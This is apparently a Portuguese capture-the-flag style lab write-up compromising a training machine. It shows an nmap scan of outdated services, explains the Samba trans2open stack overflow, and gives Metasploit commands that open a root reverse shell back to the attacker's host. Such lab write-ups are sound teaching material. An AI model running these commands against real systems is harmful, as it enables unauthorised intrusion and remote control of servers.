# Maq110 - Servidor de Arquivos — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.110`
- **Data:** 24/01/2026 *(extraída dos logs do Nmap e Metasploit)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.110
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-24 08:15 -0300
Nmap scan report for 192.168.10.110
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         WU-FTPD wu-2.6.2-5
22/tcp    open  ssh         OpenSSH 3.1p1 (protocol 1.99)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Sendmail 8.11.6
53/tcp    open  domain      ISC BIND 9.2.0
80/tcp    open  http        Apache httpd 1.3.23 ((Unix) (Red-Hat/Linux))
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd (workgroup: MYGROUP)
143/tcp   open  imap        UW imapd 2001.315rh
443/tcp   open  ssl/https   Apache/1.3.23
993/tcp   open  ssl/imaps?
995/tcp   open  ssl/pop3s?
32768/tcp open  status      1 (RPC #100024)
Service Info: OS: Linux
```

## 2. Exploração (Samba `trans2open`)

Por se tratar de uma máquina bastante antiga, investiguei a versão do Samba (`2.2.x`) e utilizei o exploit **`trans2open`**.

> **Como funciona:** quando o Samba recebe chamadas SMB complexas via subcomandos `Trans` (*Transaction*), a função `reply_trans2open` aloca um buffer de tamanho fixo sem validar adequadamente o comprimento do nome enviado. Isso permite provocar um *Stack Buffer Overflow*, sobrescrever o endereço de retorno (EIP) e redirecionar a execução para um *shellcode*.

No Metasploit:

```text
use exploit/linux/samba/trans2open
set RHOSTS 192.168.10.110
set RPORT 139
set LHOST 192.168.100.4
set PAYLOAD linux/x86/shell_reverse_tcp
run
```

```text
[*] Started reverse TCP handler on 192.168.100.4:4444
[*] 192.168.10.110:139 - Trying return address 0xbffff1fc...
[*] Command shell session 1 opened at 2026-01-24 08:53:54 -0300
```

## 3. Captura da Flag

Com a shell `root` aberta, localizei a flag:

```bash
find / -name flag.txt
```

- **Flag:** `<FLAG_REDACTED>`
